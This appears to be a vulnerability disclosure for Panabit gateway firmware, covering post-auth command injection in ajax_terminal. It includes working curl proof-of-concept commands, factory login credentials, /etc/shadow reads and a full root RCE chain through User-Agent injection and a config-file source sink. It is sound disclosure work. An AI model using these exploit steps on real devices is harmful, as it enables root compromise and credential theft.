# Panabit Smart Application Gateway

- Vendor: Beijing Panabit Software Co., Ltd. (Panabit)
- Product: Panabit Smart Application Gateway / Internet Behavior Management (PanabitFREE edition; same-source SMB/OEM/MGW series)
- Firmware Version: TANGr7p10 (`PanabitFREE_TANGr7p10_20260817_Linux3`, built 2026-08-17, x86-64)
- Vulnerability Type: Post-authentication OS Command Injection / Input Filter Bypass (6-char blacklist + prefix-match whitelist + eval re-parsing) (CWE-78 / CWE-184 / CWE-94)

## Overview

In Panabit's "terminal command" diagnostic endpoint `system/ajax_terminal`, the `action=runcmd` branch filters the operator-supplied `cmd` with a "6-character blacklist + command-name prefix whitelist", and then still hands the filtered result to `eval` for re-parsing. All three protection layers fail simultaneously: the blacklist denies only 6 characters (backtick and `; & $ ( )`, leaving `>` `<` `|` `#` etc. all allowed), the whitelist is a `substr` prefix match that validates no arguments (even `grepZZZ` passes), and `eval` re-interprets `>` `<` `|` all over again. The CGI is spawned by httpd as **root**, and the script only checks `login_level > 1` (the only gate is httpd's session-Cookie check for `/cgi-bin/**`), so any authenticated session can read arbitrary files and write/truncate arbitrary paths as root. In particular, because `print_json_head` emits the response header first and `eval` runs afterwards without redirecting output, the command's stdout **lands directly in the HTTP response body** — this is the **only "read" primitive** in the whole engagement:

`POST /cgi-bin/system/ajax_terminal?action=runcmd&cmd=grep -a root /etc/shadow`

## Vulnerability Details

The sink is in `admin/cgi-bin/system/ajax_terminal` (shell CGI, `#!/bin/sh`), at three spots (absolute line numbers):

```sh
16:		deny="`;&$()";                       # Defect 1: blacklist of only 6 chars
48:		cmpstr = substr($i, 1, length(hold_cmd[x]));   # Defect 2: prefix match + zero arg validation
64:		print_json_head
65:		eval ${eval_cmd}                     # Defect 3: eval re-parsing
```

- **Defect 1** (`:16` `deny="`;&$()"`): the blacklist denies only 6 characters (backtick, `;` `&` `$` `(` `)`); `>` `<` `|` `\` `"` `'` `*` `?` `[` `]` `{` `}` `#` and newline are **all allowed**. `>` `<` alone mean "arbitrary file write/read" and `|` means "arbitrary pipe"; the attacker **never needs a denied character** to complete the entire exploitation.
- **Defect 2** (`:48` `cmpstr = substr($i, 1, length(hold_cmd[x]))`): the whitelist compares only the **first N characters** of the token, and then writes the **entire field** (arguments and redirection included) verbatim into `eval_cmd`. Empirically `grepZZZ …` is allowed through, proving the check is "looks like" rather than "is". Consequently `grep -a root /etc/shadow>/any/path` **passes completely** because it starts with `grep`.
- **Defect 3** (`:65` `eval ${eval_cmd}`): the filter performs only a string check, while the execution stage hands the string back to the shell for **re-parsing** — redirection and pipes only take effect there.
- **Functional amplifier** (`:64-65`): `print_json_head` **first** emits the response header and `eval` **then** runs the command without redirecting its output ⇒ the command's stdout lands directly in the HTTP response body, forming a "direct-read channel for arbitrary files".

**Key pitfall**: the expanded string is re-parsed by the shell, so a bare `cmd=ps;id` hits the denied `;` and is blocked (returns `{ "code": 1, "msg": "INV_CMD!" }`); you must use the **allowed** metacharacters `>` `<` `|` instead. And the command name must start with one of the 13 whitelisted words (`ps` `top` `floweye` `cut` `grep` `wc` `sort` `netstat` `ipcs` `dmesg` `zpool` `ikectl` `ntmeye`), e.g. `grep -a root /etc/shadow`.

## Proof of Concept

**Prerequisite**: set up the environment on the analysis host 192.168.35.137 (symlink `/usr/ramdisk` + `/etc/PG.conf` + `ipe_httpd -C httpd.conf`, port 18443).

**Step 1 — log in to obtain a session Cookie** (factory credentials admin/panabit, esctool-encoded 32-hex):

```bash
CK=$(curl -sk -i -X POST https://127.0.0.1:18443/login/user.cgi \
  -d 'action=local_login&palang=ch' \
  -d 'username=590b62dd4a42161f3bcfa16e2baf6b33' \
  -d 'password=ee5c4080bbe094ffb47a84b32b8cabd8' \
  | tr -d '\r' | grep -i '^set-cookie:' | sed 's/^[Ss]et-[Cc]ookie: //; s/;.*//')
echo "$CK"
```

**Step 2 — inject the command** (post-auth):

```bash
curl -sk -b "$CK" https://127.0.0.1:18443/cgi-bin/system/ajax_terminal \
  --data-urlencode 'action=runcmd' \
  --data-urlencode 'cmd=grep -a root /etc/shadow'
```

Response body: `root:$y$j9T$eQHfsgxBazLZADxfMtPBa1$lsC.9RxiEntKKyLHbnI2qXyeEcxGbNnGLJzTqIfwhAB:20682:0:99999:7:::`

**Step 3 — root arbitrary file write / truncate** (same primitive, plus `>` redirection):

```bash
curl -sk -b "$CK" https://127.0.0.1:18443/cgi-bin/system/ajax_terminal \
  --data-urlencode 'action=runcmd' \
  --data-urlencode 'cmd=ps>/tmp/qtest/AT_PS'
```

Expected on disk: `-rw-r--r-- 1 root root 11275 /tmp/qtest/AT_PS`

## Impact

An authenticated attacker gains root arbitrary file read/write: `/etc/shadow` (all passwords offline-crackable), `admin.pem` (HTTPS private key → MITM), `license.dat`, `panabit.conf`, `/etc/webuser/*` are exfiltrated **in cleartext via the HTTP response body**; and any root-writable path can be created, overwritten or truncated, which — combined with the firmware's own `. source` sink (`sac/ajax_sac_ap:771`) — is promoted to **persistent root RCE**.

## Reproduction Result

Verified end-to-end against the real `ipe_httpd` (HTTPS 18443); the commands executed as root:

```
$ curl -sk -b "$CK" https://127.0.0.1:18443/cgi-bin/system/ajax_terminal \
    --data-urlencode 'action=runcmd' --data-urlencode 'cmd=grep -a root /etc/shadow'
root:$y$j9T$eQHfsgxBazLZADxfMtPBa1$lsC.9RxiEntKKyLHbnI2qXyeEcxGbNnGLJzTqIfwhAB:20682:0:99999:7:::

$ curl -sk -b "$CK" https://127.0.0.1:18443/cgi-bin/system/ajax_terminal \
    --data-urlencode 'action=runcmd' --data-urlencode 'cmd=grep -a admin /home/iotsec-zone/fw_work/panabit_tangr7p10/PanabitFREE_TANGr7p10_20260817_Linux3/admin/.htpasswd'
admin:panabit
```

Full-chain root RCE (content-controlled write + the firmware's own `. source` payout):

```
$ curl -sk -b "$CK" -A '=x id>/tmp/qtest/AT4_RCE #' \
    https://127.0.0.1:18443/cgi-bin/system/ajax_terminal \
    --data-urlencode 'action=runcmd' \
    --data-urlencode 'cmd=grep -a HTTP_USER_AGENT /proc/self/environ>/tmp/pb_sim/panaetc/ifadmin.conf'
$ printf 'dummy-ap-row\n' > /tmp/qtest/at4_up.bin
$ curl -sk -b "$CK" https://127.0.0.1:18443/cgi-bin/sac/ajax_sac_ap \
    -F 'action=import_upgrde' -F 'model=z' \
    -F 'file=@/tmp/qtest/at4_up.bin' -F 'filename=at4_up.bin'
$ cat /tmp/qtest/AT4_RCE
uid=0(root) gid=0(root) groups=0(root)
```

Both the arbitrary file read and the full-chain RCE were validated end to end (`uid=0(root)` was produced by the firmware's own CGI `sac/ajax_sac_ap:771` via `. source`). Only non-destructive commands (`grep`/`ps`/`id`) were used; no reboot/restore/upgrade was invoked.
